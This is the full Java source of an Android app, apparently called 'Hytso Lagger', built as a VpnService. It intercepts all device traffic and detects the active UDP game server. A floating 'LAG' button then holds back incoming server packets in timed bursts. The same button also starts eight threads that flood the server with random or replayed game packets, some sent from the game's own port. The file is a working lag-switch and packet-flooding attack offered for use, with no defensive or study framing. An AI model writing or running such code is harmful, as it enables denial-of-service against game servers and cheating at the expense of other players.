package com.venice.lagger;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.net.VpnService;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import android.system.Os;
import android.system.OsConstants;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.TextView;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketAddress;
import java.util.Arrays;
import java.util.Map;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;

public class OverlayService extends VpnService {

    private static final String VPN_IP = "10.8.0.2";
    private static final byte[] VPN_B = {10, 8, 0, 2};

    private final Handler main = new Handler(Looper.getMainLooper());
    private final Random rnd = new Random();
    private final Object wlock = new Object();

    private ParcelFileDescriptor tun;
    private FileInputStream tin;
    private FileOutputStream tout;
    private volatile boolean running = false;
    private volatile boolean lag = false;
    private volatile boolean hold = false;

    private final Map<String, Integer> hits = new ConcurrentHashMap<>();
    private final Map<String, Long> seenIn = new ConcurrentHashMap<>();
    private final Map<String, UdpF> socks = new ConcurrentHashMap<>();
    private final Map<String, Tcp> tcps = new ConcurrentHashMap<>();

    private volatile String tKey = null;
    private volatile byte[] tIp = null;
    private volatile int tPort = 0;
    private volatile long tSet = 0;
    private volatile int gamePort = 0;
    private volatile byte[] realPkt = null;
    private volatile int state = 0;

    private WindowManager wm;
    private TextView fab;
    private WindowManager.LayoutParams lp;

    static class UdpF {
        DatagramSocket s;
        volatile int sp;
    }

    static class Tcp {
        volatile Socket s;
        volatile OutputStream out;
        volatile int ourSeq;
        volatile int theirSeq;
    }

    @Override public IBinder onBind(android.content.Intent i) { return null; }

    @Override public void onCreate() {
        super.onCreate();
        NotificationChannel ch = new NotificationChannel("lag", "Lagger", NotificationManager.IMPORTANCE_MIN);
        ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
        Notification n = new Notification.Builder(this, "lag")
                .setContentTitle("Hytso Lagger")
                .setContentText("attivo")
                .setSmallIcon(android.R.drawable.ic_menu_compass)
                .setOngoing(true)
                .build();
        startForeground(1, n);
        ui();
    }

    @Override public int onStartCommand(android.content.Intent i, int f, int s) {
        if (!running) up();
        return START_STICKY;
    }

    @Override public void onRevoke() { down(); }

    @Override public void onDestroy() { down(); super.onDestroy(); }

    // ---------------- TUNNEL ----------------

    private void up() {
        if (running) return;
        Builder b = new Builder();
        b.setSession("HytsoLagger");
        b.addAddress(VPN_IP, 32);
        b.addRoute("0.0.0.0", 0);
        b.addDnsServer("1.1.1.1");
        b.addDnsServer("8.8.8.8");
        b.setMtu(1400);
        try { b.addDisallowedApplication(getPackageName()); } catch (Exception e) {}
        try { tun = b.establish(); } catch (Exception e) { return; }
        if (tun == null) return;
        try { Os.fcntlInt(tun.getFileDescriptor(), OsConstants.F_SETFL, 0); } catch (Exception e) {}
        tin = new FileInputStream(tun.getFileDescriptor());
        tout = new FileOutputStream(tun.getFileDescriptor());
        running = true;
        new Thread(this::reader).start();
        new Thread(this::detect).start();
        new Thread(this::watch).start();
    }

    private void down() {
        lag = false;
        hold = false;
        running = false;
        try { if (tin != null) tin.close(); } catch (Exception e) {}
        try { if (tun != null) tun.close(); } catch (Exception e) {}
        for (UdpF u : socks.values()) { try { u.s.close(); } catch (Exception e) {} }
        socks.clear();
        for (Tcp t : tcps.values()) { try { if (t.s != null) t.s.close(); } catch (Exception e) {} }
        tcps.clear();
        tun = null; tin = null; tout = null;
    }

    private void reader() {
        byte[] buf = new byte[32768];
        while (running) {
            int n;
            try { n = tin.read(buf); } catch (Exception e) { break; }
            if (n <= 0) continue;
            if (((buf[0] >> 4) & 0xF) != 4) continue;
            int ihl = (buf[0] & 0xF) * 4;
            if (n < ihl + 20) continue;
            int proto = buf[9] & 0xFF;
            int sp = ((buf[ihl] & 0xFF) << 8) | (buf[ihl + 1] & 0xFF);
            int dp = ((buf[ihl + 2] & 0xFF) << 8) | (buf[ihl + 3] & 0xFF);
            String sip = ipStr(buf, 12);
            String dip = ipStr(buf, 16);

            if (proto == 17) {
                if (n < ihl + 8) continue;
                boolean in = dip.equals(VPN_IP);
                if (in && publicIp(sip)) seenIn.put(sip + ":" + sp, System.currentTimeMillis());
                udp(dip, dp, sp, in, buf, ihl + 8, n - ihl - 8);
            } else if (proto == 6) {
                if (dip.equals(VPN_IP)) {
                    tcp(dip, dp, sp, buf, ihl, n);
                }
            }
        }
    }

    private void udp(String dip, int dport, int sport, boolean in, byte[] buf, int off, int len) {
        if (in || !publicIp(dip) || dport == 53) {
            forward(dip, dport, sport, buf, off, len);
            return;
        }
        String k = dip + ":" + dport;
        Long seen = seenIn.get(k);
        boolean live = seen != null && System.currentTimeMillis() - seen < 4000;

        if (live) {
            Integer c = hits.get(k);
            hits.put(k, c == null ? 1 : c + 1);
            if (k.equals(tKey)) {
                gamePort = sport;
                if (len > 8) realPkt = Arrays.copyOfRange(buf, off, off + Math.min(len, 400));
            }
        }
        forward(dip, dport, sport, buf, off, len);
    }

    private void forward(String dip, int dport, int sport, byte[] buf, int off, int len) {
        String key = dip + ":" + dport;
        UdpF u = socks.get(key);
        if (u == null) {
            try {
                final DatagramSocket ds = new DatagramSocket();
                protect(ds);
                final UdpF nu = new UdpF();
                nu.s = ds;
                nu.sp = sport;
                socks.put(key, nu);
                final String fdip = dip;
                final int fdport = dport;
                new Thread(() -> {
                    byte[] rb = new byte[65535];
                    DatagramPacket rp = new DatagramPacket(rb, rb.length);
                    while (running && !ds.isClosed()) {
                        try {
                            rp.setLength(rb.length);
                            ds.receive(rp);
                            if (hold && key.equals(tKey)) continue;
                            byte[] o = mk(17, ip2b(fdip), fdport, VPN_B, nu.sp, 0, 0, 0,
                                    rp.getData(), rp.getOffset(), rp.getLength());
                            write(o);
                        } catch (Exception e) { break; }
                    }
                }).start();
                u = nu;
            } catch (Exception e) { return; }
        }
        u.sp = sport;
        try {
            u.s.send(new DatagramPacket(buf, off, len, InetAddress.getByAddress(ip2b(dip)), dport));
        } catch (Exception e) {}
    }

    private void tcp(String dip, int dport, int sport, byte[] buf, int ihl, int n) {
        if (n < ihl + 20) return;
        int seq = be32(buf, ihl + 4);
        int flags = buf[ihl + 13] & 0xFF;
        int hl = ((buf[ihl + 12] >> 4) & 0xF) * 4;
        int doff = ihl + hl;
        int dlen = n - doff;
        String k = dip + ":" + dport + ":" + sport;
        byte[] dipb = ip2b(dip);
        Tcp t = tcps.get(k);

        if (t == null) {
            if ((flags & 0x02) == 0) return;
            final Tcp nt = new Tcp();
            nt.ourSeq = rnd.nextInt(100000) + 1000;
            nt.theirSeq = seq + 1;
            tcps.put(k, nt);
            new Thread(() -> connect(k, nt, dipb, dport, sport)).start();
            return;
        }

        if (t.s == null) return;

        if ((flags & 0x04) != 0 || (flags & 0x01) != 0) {
            tcps.remove(k);
            try { t.s.close(); } catch (Exception e) {}
            return;
        }
        if (dlen > 0 && t.out != null) {
            try { t.out.write(buf, doff, dlen); } catch (Exception e) {}
            t.theirSeq = seq + dlen;
            write(mk(6, dipb, dport, VPN_B, sport, 0x10, t.ourSeq, t.theirSeq, null, 0, 0));
        }
    }

    private void connect(String k, Tcp t, byte[] dipb, int dport, int sport) {
        try {
            Socket s = new Socket();
            protect(s);
            s.connect(new InetSocketAddress(InetAddress.getByAddress(dipb), dport), 5000);
            t.out = s.getOutputStream();
            t.s = s;
            write(mk(6, dipb, dport, VPN_B, sport, 0x12, t.ourSeq, t.theirSeq, null, 0, 0));
            t.ourSeq++;
            new Thread(() -> tcpRead(k, t, dipb, dport, sport)).start();
        } catch (Exception e) {
            tcps.remove(k);
            write(mk(6, dipb, dport, VPN_B, sport, 0x14, t.ourSeq, t.theirSeq, null, 0, 0));
        }
    }

    private void tcpRead(String k, Tcp t, byte[] dipb, int dport, int sport) {
        byte[] rb = new byte[16384];
        try {
            InputStream in = t.s.getInputStream();
            while (running) {
                int r = in.read(rb);
                if (r < 0) break;
                write(mk(6, dipb, dport, VPN_B, sport, 0x18, t.ourSeq, t.theirSeq, rb, 0, r));
                t.ourSeq += r;
            }
        } catch (Exception e) {}
        tcps.remove(k);
        try { if (t.s != null) t.s.close(); } catch (Exception e) {}
        write(mk(6, dipb, dport, VPN_B, sport, 0x11, t.ourSeq, t.theirSeq, null, 0, 0));
    }

    // ---------------- BERSAGLIO ----------------

    private void detect() {
        while (running) {
            sleep(1500);
            String best = null;
            int bc = 0;
            long now = System.currentTimeMillis();
            for (Map.Entry<String, Integer> e : hits.entrySet()) {
                Long s = seenIn.get(e.getKey());
                if (s == null || now - s > 5000) continue;
                int v = e.getValue() == null ? 0 : e.getValue();
                if (v > bc) { bc = v; best = e.getKey(); }
            }
            if (best != null && bc >= 2) {
                if (!best.equals(tKey)) {
                    tKey = best;
                    String[] pr = best.split(":");
                    tIp = ip2b(pr[0]);
                    tPort = Integer.parseInt(pr[1]);
                    tSet = System.currentTimeMillis();
                    gamePort = 0;
                    realPkt = null;
                }
            } else if (tKey != null) {
                tKey = null;
                tIp = null;
                tPort = 0;
                realPkt = null;
            }
            for (Map.Entry<String, Integer> e : hits.entrySet()) {
                Integer v = e.getValue();
                e.setValue(v == null ? 0 : v / 2);
            }
            hits.entrySet().removeIf(e -> e.getValue() == null || e.getValue() == 0);
        }
    }

    private void watch() {
        while (running) {
            sleep(400);
            int want = !lag ? 0 : (tIp == null ? 1 : 2);
            if (want != state) {
                final int w = want;
                main.post(() -> paint(w));
            }
        }
    }

    // ---------------- LAG ----------------

    private void toggle() {
        if (lag) {
            lag = false;
            hold = false;
            main.post(() -> paint(0));
            return;
        }
        lag = true;
        for (int i = 0; i < 8; i++) {
            final int id = i;
            new Thread(() -> blast(id)).start();
        }
        new Thread(this::rhythm).start();
        main.post(() -> paint(tIp == null ? 1 : 2));
    }

    private void rhythm() {
        while (lag) {
            if (tIp == null || System.currentTimeMillis() - tSet < 4000) {
                hold = false;
                sleep(200);
                continue;
            }
            hold = true;
            sleep(1300);
            hold = false;
            sleep(800);
        }
        hold = false;
    }

    private void blast(int id) {
        boolean session = id < 2;
        boolean copy = id < 6;
        DatagramSocket s = null;
        int bound = -1;
        byte[] base = new byte[1400];
        rnd.nextBytes(base);
        DatagramPacket dp = new DatagramPacket(base, 0);
        InetAddress addr = null;
        byte[] addrFor = null;
        int burst = 0;
        int counter = 0;

        while (lag) {
            byte[] ip = tIp;
            int port = tPort;
            if (ip == null || port == 0) { sleep(120); continue; }

            if (s == null || (session && bound != gamePort)) {
                try { if (s != null) s.close(); } catch (Exception e) {}
                s = null;
                if (session && gamePort > 0) {
                    try {
                        DatagramSocket ds = new DatagramSocket((SocketAddress) null);
                        ds.setReuseAddress(true);
                        ds.bind(new InetSocketAddress(gamePort));
                        protect(ds);
                        s = ds;
                        bound = gamePort;
                    } catch (Exception e) { bound = gamePort; }
                }
                if (s == null) {
                    try {
                        DatagramSocket ds = new DatagramSocket();
                        protect(ds);
                        s = ds;
                    } catch (Exception e) { s = null; }
                }
                if (s == null) { sleep(200); continue; }
            }

            if (addrFor != ip) {
                try { addr = InetAddress.getByAddress(ip); addrFor = ip; } catch (Exception e) { sleep(50); continue; }
            }

            byte[] real = realPkt;
            int len;
            if (copy && real != null) {
                len = real.length;
                if (len > 1400) len = 1400;
                System.arraycopy(real, 0, base, 0, len);
                counter += 7;
                base[len - 1] = (byte) counter;
                base[len - 2] = (byte) (counter >> 8);
                if (len > 8) base[8] = (byte) (counter >> 16);
            } else {
                len = 900 + rnd.nextInt(500);
                counter += 7;
                base[0] = (byte) (counter >> 24);
                base[1] = (byte) (counter >> 16);
                base[2] = (byte) (counter >> 8);
                base[3] = (byte) counter;
            }

            dp.setData(base);
            dp.setLength(len);
            dp.setAddress(addr);
            dp.setPort(port);
            try {
                s.send(dp);
            } catch (Exception e) {
                try { s.close(); } catch (Exception e2) {}
                s = null;
            }

            if (++burst >= (copy ? 10 : 16)) {
                burst = 0;
                sleep(copy ? 6 : 5);
            }
        }
        try { if (s != null) s.close(); } catch (Exception e) {}
    }

    // ---------------- UI ----------------

    private void ui() {
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        fab = new TextView(this);
        int dp = (int) getResources().getDisplayMetrics().density;
        fab.setText("LAG");
        fab.setTextSize(15);
        fab.setTextColor(Color.WHITE);
        fab.setGravity(Gravity.CENTER);
        fab.setTypeface(null, android.graphics.Typeface.BOLD);

        lp = new WindowManager.LayoutParams(
                72 * dp, 72 * dp,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP | Gravity.START;
        lp.x = 24;
        lp.y = 260;

        fab.setOnTouchListener(new View.OnTouchListener() {
            float dx, dy; int sx, sy; long t0; boolean moved;
            @Override public boolean onTouch(View v, MotionEvent e) {
                switch (e.getActionMasked()) {
                    case MotionEvent.ACTION_DOWN:
                        dx = lp.x - e.getRawX();
                        dy = lp.y - e.getRawY();
                        sx = lp.x; sy = lp.y;
                        t0 = System.currentTimeMillis();
                        moved = false;
                        return true;
                    case MotionEvent.ACTION_MOVE:
                        lp.x = (int) (e.getRawX() + dx);
                        lp.y = (int) (e.getRawY() + dy);
                        if (Math.abs(lp.x - sx) > 18 || Math.abs(lp.y - sy) > 18) moved = true;
                        wm.updateViewLayout(fab, lp);
                        return true;
                    case MotionEvent.ACTION_UP:
                        if (!moved && System.currentTimeMillis() - t0 < 400) toggle();
                        return true;
                }
                return false;
            }
        });
        try { wm.addView(fab, lp); } catch (Exception e) {}
        paint(0);
    }

    private void paint(int st) {
        state = st;
        GradientDrawable g = new GradientDrawable();
        g.setCornerRadius(20 * getResources().getDisplayMetrics().density);
        g.setColor(st == 2 ? 0xDD00AA44 : (st == 1 ? 0xDDBB2222 : 0xDD141414));
        g.setStroke(3, st == 2 ? 0xFF55FF99 : (st == 1 ? 0xFFFF6666 : 0xFF555555));
        fab.setBackground(g);
        fab.setText("LAG");
    }

    // ---------------- UTILS ----------------

    private void write(byte[] p) {
        synchronized (wlock) {
            try { tout.write(p); } catch (Exception e) {}
        }
    }

    private byte[] mk(int proto, byte[] sIp, int sp, byte[] dIp, int dp, int flags, int seq, int ack,
                      byte[] data, int off, int len) {
        int seg = (proto == 17 ? 8 : 20) + len;
        byte[] p = new byte[20 + seg];
        p[0] = 0x45;
        p[2] = (byte) (seg >> 8);
        p[3] = (byte) seg;
        p[4] = 0x30;
        p[6] = 0x40;
        p[8] = 64;
        p[9] = (byte) proto;
        System.arraycopy(sIp, 0, p, 12, 4);
        System.arraycopy(dIp, 0, p, 16, 4);
        int ic = csum(p, 0, 20);
        p[10] = (byte) (ic >> 8);
        p[11] = (byte) ic;

        p[20] = (byte) (sp >> 8);
        p[21] = (byte) sp;
        p[22] = (byte) (dp >> 8);
        p[23] = (byte) dp;

        if (proto == 17) {
            p[24] = (byte) (seg >> 8);
            p[25] = (byte) seg;
            if (len > 0) System.arraycopy(data, off, p, 28, len);
            int uc = pseudo(sIp, dIp, 17, p, 20, seg);
            if (uc == 0) uc = 0xFFFF;
            p[26] = (byte) (uc >> 8);
            p[27] = (byte) uc;
        } else {
            p[24] = (byte) (seq >> 24);
            p[25] = (byte) (seq >> 16);
            p[26] = (byte) (seq >> 8);
            p[27] = (byte) seq;
            p[28] = (byte) (ack >> 24);
            p[29] = (byte) (ack >> 16);
            p[30] = (byte) (ack >> 8);
            p[31] = (byte) ack;
            p[32] = 0x50;
            p[33] = (byte) flags;
            p[34] = 0x40;
            if (len > 0) System.arraycopy(data, off, p, 40, len);
            int tc = pseudo(sIp, dIp, 6, p, 20, seg);
            p[36] = (byte) (tc >> 8);
            p[37] = (byte) tc;
        }
        return p;
    }

    private static int csum(byte[] b, int off, int len) {
        long sum = 0;
        int i = off;
        while (len > 1) {
            sum += ((b[i] & 0xFF) << 8) | (b[i + 1] & 0xFF);
            i += 2;
            len -= 2;
        }
        if (len == 1) sum += (b[i] & 0xFF) << 8;
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }

    private static int pseudo(byte[] sIp, byte[] dIp, int proto, byte[] seg, int off, int len) {
        long sum = 0;
        sum += ((sIp[0] & 0xFF) << 8) | (sIp[1] & 0xFF);
        sum += ((sIp[2] & 0xFF) << 8) | (sIp[3] & 0xFF);
        sum += ((dIp[0] & 0xFF) << 8) | (dIp[1] & 0xFF);
        sum += ((dIp[2] & 0xFF) << 8) | (dIp[3] & 0xFF);
        sum += proto;
        sum += len;
        int i = off, n = len;
        while (n > 1) {
            sum += ((seg[i] & 0xFF) << 8) | (seg[i + 1] & 0xFF);
            i += 2;
            n -= 2;
        }
        if (n == 1) sum += (seg[i] & 0xFF) << 8;
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }

    private static int be32(byte[] b, int o) {
        return ((b[o] & 0xFF) << 24) | ((b[o + 1] & 0xFF) << 16) | ((b[o + 2] & 0xFF) << 8) | (b[o + 3] & 0xFF);
    }

    private static String ipStr(byte[] b, int o) {
        return (b[o] & 0xFF) + "." + (b[o + 1] & 0xFF) + "." + (b[o + 2] & 0xFF) + "." + (b[o + 3] & 0xFF);
    }

    private static byte[] ip2b(String s) {
        String[] pr = s.split("\\.");
        return new byte[]{(byte) Integer.parseInt(pr[0]), (byte) Integer.parseInt(pr[1]),
                (byte) Integer.parseInt(pr[2]), (byte) Integer.parseInt(pr[3])};
    }

    private static boolean publicIp(String s) {
        if (s.startsWith("10.") || s.startsWith("127.") || s.startsWith("192.168.")) return false;
        if (s.startsWith("172.")) {
            String[] pr = s.split("\\.");
            if (pr.length > 1) {
                int o = Integer.parseInt(pr[1]);
                if (o >= 16 && o <= 31) return false;
            }
        }
        return !s.startsWith("169.254.");
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (Exception e) {}
    }
}
